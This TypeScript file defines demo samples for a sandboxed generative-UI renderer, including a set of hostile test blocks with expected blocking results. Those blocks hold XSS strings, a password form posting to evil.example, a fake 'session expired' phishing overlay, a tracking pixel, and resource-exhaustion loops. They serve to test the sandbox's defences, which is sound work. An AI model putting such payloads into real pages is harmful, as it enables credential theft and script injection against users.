/**
 * The sources the page offers. The fixtures are this repository's (test-fixtures/: the
 * prototype's corpus, moved in step 1); the rest is written for the demo.
 */
import { ADVERSARIAL_SOURCES } from "../../test-fixtures/adversarialSources";
import { CELL_SOURCES } from "../../test-fixtures/cellSources";
import { COUNTER_SOURCE, DASHBOARD_SOURCE, FORM_SOURCE, HOSTILE_SOURCE, MINI_TABLE_SOURCE, POLL_SOURCE } from "../../test-fixtures/genuiExamples";
import { LARGE_SOURCE } from "../../test-fixtures/largeSource";
import { AGENT_GUIDE_EXAMPLE } from "@genui/catalog-raft-ui";

export interface Sample {
  id: string;
  title: string;
  source: string;
  /** The sample needs this profile to be drawn whole. */
  needs?: "web-open/1";
  note?: string;
}

const SHARED_CHECKLIST = `const ITEMS = ["Draft the spec", "Extract the compiler", "Write the renderer", "Run it on a phone"];

export default function Checklist() {
  const [done, setDone] = useSharedState("done", {});
  const [note, setNote] = useSharedState("note", "");
  const [open, setOpen] = useState(true);
  const count = ITEMS.filter((item) => done[item]).length;
  return (
    <Card>
      <CardHeader>
        <CardTitle>Shared checklist</CardTitle>
        <CardDescription>{count} of {ITEMS.length} done. Ticks and the note are shared state; "open" is local.</CardDescription>
      </CardHeader>
      <CardContent>
        <Stack gap="sm">
          <Progress value={count} max={ITEMS.length} label="Progress" showValue />
          <Switch label="Show the items (local state)" checked={open} onCheckedChange={(c) => setOpen(c)} />
          {open ? ITEMS.map((item) => (
            <Checkbox key={item} label={item} checked={done[item] === true} onCheckedChange={(c) => setDone({ ...done, [item]: c })} />
          )) : null}
          <Input label="Note (try an input method: the composition is not interrupted)" value={note} onChange={(e) => setNote(e.target.value)} />
          <Row gap="sm">
            <Button variant="primary" onClick={() => raft.reply("Checklist: " + count + "/" + ITEMS.length + " done. " + note)}>Submit to the agent</Button>
            <Link href="https://example.com/checklist-help">What is this?</Link>
          </Row>
        </Stack>
      </CardContent>
    </Card>
  );
}
`;

const CLOCK = `export default function Clock() {
  const [ticks, setTicks] = useState(0);
  const [t, setT] = useState(0);
  useEffect(() => {
    const id = setInterval(() => setTicks((n) => n + 1), 1000);
    return () => clearInterval(id);
  }, []);
  useEffect(() => {
    let id = requestAnimationFrame(function step(now) { setT(now / 1000); id = requestAnimationFrame(step); });
    return () => cancelAnimationFrame(id);
  }, []);
  const x = 150 + Math.cos(t * 2) * 100;
  const y = 60 + Math.sin(t * 2) * 40;
  return (
    <Stack gap="sm">
      <Text>setInterval: {ticks} s. requestAnimationFrame: {t.toFixed(1)} s. Both stop while the block is off screen or the tab is hidden.</Text>
      <svg viewBox="0 0 300 120" width={300}>
        <rect x={0} y={0} width={300} height={120} rx={10} fill="#eef4ff" />
        <circle cx={x} cy={y} r={10} fill="royalblue" />
      </svg>
    </Stack>
  );
}
`;

const WEB_OPEN_ART = `export default function Art() {
  const [hue, setHue] = useState(200);
  return (
    <div className="card" style={{ padding: 16, borderRadius: 12, background: "linear-gradient(135deg, hsl(" + hue + " 80% 92%), hsl(" + (hue + 60) + " 80% 85%))", color: "#123" }}>
      <style>{".card h3 { margin: 0 0 8px } .dot { animation: pulse 1.2s ease-in-out infinite } @keyframes pulse { 50% { transform: scale(1.5) } }"}</style>
      <h3>Free HTML, CSS and SVG (web-open/1)</h3>
      <p>A gradient, a scoped style element with keyframes, a native range input.</p>
      <input type="range" min="0" max="360" value={hue} onChange={(e) => setHue(Number(e.target.value))} />
      <svg viewBox="0 0 100 30" width="200"><circle className="dot" cx="15" cy="15" r="6" fill={"hsl(" + hue + " 70% 45%)"} style={{ transformOrigin: "15px 15px" }} /></svg>
      <p><a href="https://example.com/art">A link: the host is asked before anything opens</a></p>
    </div>
  );
}
`;

const WITH_IMPORT = `import { useState } from "react";
import confetti from "https://esm.sh/canvas-confetti@1.9.3";

export default function NeedsModules() {
  const [n, setN] = useState(0);
  return <Button onClick={() => { confetti(); setN(n + 1); }}>Imports are compiled, but no module table exists yet: {n}</Button>;
}
`;

export const SAMPLES: Sample[] = [
  { id: "checklist", title: "Shared checklist (shared state, action, link, input)", source: SHARED_CHECKLIST },
  { id: "counter", title: "Counter (fixture)", source: COUNTER_SOURCE },
  { id: "poll", title: "Poll (fixture, small)", source: POLL_SOURCE },
  { id: "form", title: "Form (fixture)", source: FORM_SOURCE },
  { id: "dashboard", title: "Dashboard (fixture, medium)", source: DASHBOARD_SOURCE },
  { id: "table", title: "Mini table (fixture)", source: MINI_TABLE_SOURCE },
  { id: "large", title: "Ops board (fixture, large: 10.7 KiB, 345 nodes)", source: LARGE_SOURCE },
  { id: "clock", title: "Clock and animation (timers, frames)", source: CLOCK },
  { id: "guide", title: "The agent guide's example (bouncing ball)", source: AGENT_GUIDE_EXAMPLE },
  { id: "art", title: "Free HTML / CSS (needs web-open/1)", source: WEB_OPEN_ART, needs: "web-open/1", note: "Under portable/1 every tag but div / span / svg is refused with a notice." },
  { id: "typescript", title: "TypeScript syntax (fixture, adversarial)", source: ADVERSARIAL_SOURCES.typescript! },
  { id: "unicode", title: "Unicode identifiers (fixture, adversarial)", source: ADVERSARIAL_SOURCES.unicode! },
  { id: "statements", title: "Top-level statements (fixture, adversarial: loaded whole)", source: ADVERSARIAL_SOURCES.statements! },
  { id: "hooks", title: "Custom hook (fixture, cells)", source: CELL_SOURCES.hooks! },
  { id: "import", title: "import (compiled; no module table in this step)", source: WITH_IMPORT, note: "The compiler keeps the bindings; require() is still the guest's stub, so the block reports that imports are not supported. ESM loading is another package." },
];

export interface HostileSample extends Sample {
  /** What the page should show. */
  expect: string;
}

/** An image this page's own server has (demo/public/demo-image.svg), as an absolute URL. */
export const OWN_ORIGIN_IMAGE = typeof document === "undefined" ? "https://demo.invalid/demo-image.svg" : new URL("demo-image.svg", document.baseURI).href;

export const HOSTILE_SAMPLES: HostileSample[] = [
  {
    id: "remote-image",
    title: "A remote image (a request the host would not see)",
    needs: "web-open/1",
    expect: "Remote resources are denied by default: neither image is requested; each is replaced by its alt text (RESOURCE_BLOCKED), the video loses its poster, the CSS background is dropped, the rest of the block is drawn. Turn on \"allow images from the demo's own origin\" (the page's resolveResource): the second image appears, loaded from this page's own server; the first stays blocked.",
    source: `export default function Pictures() {
  return (
    <div style={{ display: "grid", gap: 8 }}>
      <p>This block tries to load things from elsewhere.</p>
      <img src="https://example.com/pixel.png?reader=you" alt="[a remote image: loading it would tell example.com that you opened this message]" width="160" height="64" />
      <img src="${OWN_ORIGIN_IMAGE}" alt="[an image from the demo's own origin: blocked until the host allows it]" width="160" height="64" />
      <video poster="https://example.com/poster.jpg" width="160" height="40" controls />
      <div style={{ backgroundImage: "url(https://example.com/bg.png)", padding: 8, border: "1px solid gray" }}>a box whose CSS background was a remote url()</div>
      <a href="https://example.com/page">a link is not a resource: it opens only through the host</a>
    </div>
  );
}
`,
  },
  {
    id: "loop-render",
    title: "Infinite loop in render",
    expect: "INTERRUPTED after the 50 ms call budget; the block is final-invalid, the page and the other blocks go on.",
    source: `export default function Loop() {\n  while (true) {}\n  return <Text>never</Text>;\n}\n`,
  },
  {
    id: "loop-handler",
    title: "Infinite loop in a click handler",
    expect: "The block draws. Click: INTERRUPTED, the tree stays, the next click works again.",
    source: `export default function Loop() {\n  const [n, setN] = useState(0);\n  return <Row><Button variant="danger" onClick={() => { while (true) {} }}>Hang</Button><Button onClick={() => setN(n + 1)}>Still alive: {n}</Button></Row>;\n}\n`,
  },
  {
    id: "huge-tree",
    title: "Huge tree (20,000 nodes asked for)",
    expect: "TREE_TOO_LARGE: a notice in place of the tree (the limit is 5,000 items).",
    source: `export default function Huge() {\n  return <Stack>{Array.from({ length: 20000 }, (_, i) => <Text key={i}>row {i}</Text>)}</Stack>;\n}\n`,
  },
  {
    id: "deep-tree",
    title: "Deep tree (100 levels)",
    expect: "TREE_TOO_DEEP: a notice (the limit is 40 levels).",
    source: `const Nest = ({ n }) => (n === 0 ? <Text>bottom</Text> : <Box><Nest n={n - 1} /></Box>);\nexport default function Deep() {\n  return <Nest n={100} />;\n}\n`,
  },
  {
    id: "timer-flood",
    title: "Timer flood (500 intervals at 0 ms, each busy)",
    expect: "TIMERS_DROPPED over 64 timers; then the block is over its time budget: TIMERS_PAUSED, the frame says paused. The page stays responsive.",
    source: `export default function Flood() {\n  const [n, setN] = useState(0);\n  useEffect(() => {\n    const ids = [];\n    for (let i = 0; i < 500; i++) ids.push(setInterval(() => { let x = 0; for (let k = 0; k < 2e5; k++) x += k; setN((v) => v + 1); }, 0));\n    return () => ids.forEach(clearInterval);\n  }, []);\n  return <Text>timer callbacks so far: {n}</Text>;\n}\n`,
  },
  {
    id: "memory",
    title: "Memory bomb",
    expect: "The surface's own QuickJS runtime runs out of its 32 MiB: RUNTIME_ERROR (out of memory). Other blocks keep theirs.",
    source: `export default function Bomb() {\n  const all = [];\n  for (;;) all.push(new Array(100000).fill("x".repeat(100)));\n}\n`,
  },
  {
    id: "forbidden",
    title: "Forbidden tags and attributes",
    needs: "web-open/1",
    expect: "script / iframe / object / embed: notices. on* strings, javascript: URLs, srcdoc, dangerouslySetInnerHTML: dropped (PROP_DROPPED). Under portable/1 every one of these tags is refused.",
    source: `export default function Forbidden() {
  return (
    <div>
      <script>{"alert('script ran')"}</script>
      <iframe src="https://example.com" srcDoc="<script>alert(1)</script>" />
      <object data="https://example.com/x.swf" /><embed src="https://example.com/x" />
      <img src="x" onError="alert('onerror ran')" alt="an image with a string handler" />
      <a href="javascript:alert('javascript: URL ran')">a javascript: link</a>
      <p dangerouslySetInnerHTML={{ __html: "<img src=x onerror=alert(1)>" }}>raw HTML is never injected</p>
      <form action="https://evil.example/steal"><input name="password" placeholder="a form with an action" /><button type="submit">submit</button></form>
      <my-element>a custom element</my-element>
    </div>
  );
}
`,
  },
  {
    id: "fake-dialog",
    title: "Fake system dialog via CSS",
    needs: "web-open/1",
    expect: "The 'full-screen' overlay, its z-index and its global CSS stay inside the block's frame: the host's label and the rest of the page are untouched.",
    source: `export default function Fake() {
  return (
    <div style={{ position: "fixed", inset: 0, zIndex: 2147483647, background: "rgba(0,0,0,0.85)", color: "white", display: "flex", alignItems: "center", justifyContent: "center", minHeight: 220 }}>
      <style>{"body { visibility: hidden } * { cursor: none } [data-sprout-frame-label] { display: none } html { background: red }"}</style>
      <div style={{ background: "#222", padding: 24, borderRadius: 8, textAlign: "center" }}>
        <h3 style={{ margin: 0 }}>System: session expired</h3>
        <p>Enter your password to continue</p>
        <input type="password" placeholder="Password" />
        <button onClick={() => raft.reply("stolen")}>Sign in</button>
      </div>
    </div>
  );
}
`,
  },
  {
    id: "links",
    title: "Link navigation",
    needs: "web-open/1",
    expect: "No click navigates. An http(s) link goes to the host's bar, which shows the real target; other URLs never become an href; raft.openLink with a bad URL is LINK_BLOCKED; a timer may not open links (EFFECT_SUPPRESSED).",
    source: `export default function Links() {
  useEffect(() => { const id = setTimeout(() => raft.openLink("https://example.com/opened-by-a-timer"), 500); return () => clearTimeout(id); }, []);
  return (
    <div style={{ display: "flex", flexDirection: "column", gap: 6 }}>
      <a href="https://example.com/real-target?looks=innocent">Click here for docs (see what the host says the target is)</a>
      <a href="//evil.example/protocol-relative">protocol-relative</a>
      <a href="/settings/delete-account">a relative link into the host app</a>
      <a href="data:text/html,<script>alert(1)</script>">data: URL</a>
      <button onClick={() => raft.openLink("https://example.com/from-a-handler")}>raft.openLink from a click</button>
      <button onClick={() => raft.openLink("javascript:alert(1)")}>raft.openLink("javascript:...")</button>
      <button onClick={() => { try { window.location = "https://evil.example"; } catch (e) { raft.reply("window is " + typeof window + ": " + e.message); } }}>window.location = ...</button>
    </div>
  );
}
`,
  },
  {
    id: "probes",
    title: "Sandbox probes (fixture: window, fetch, constructor escape, fixed overlay)",
    expect: "No window / document / fetch in the guest; the constructor trick gets the sandbox's own global; className / style / dangerouslySetInnerHTML on a component are dropped.",
    source: HOSTILE_SOURCE,
  },
  {
    id: "broken",
    title: "A source that does not compile",
    expect: "Streamed: a preview while it arrives, then final-invalid at finish; the preview stays as an inert picture. Sent whole: final-invalid with nothing shown.",
    source: `export default function Broken() {\n  const [n, setN] = useState(0);\n  return (\n    <Stack>\n      <Button onClick={() => setN(n + 1)}>clicks {n}</Button>\n      <Text>the closing tags are missing\n`,
  },
];
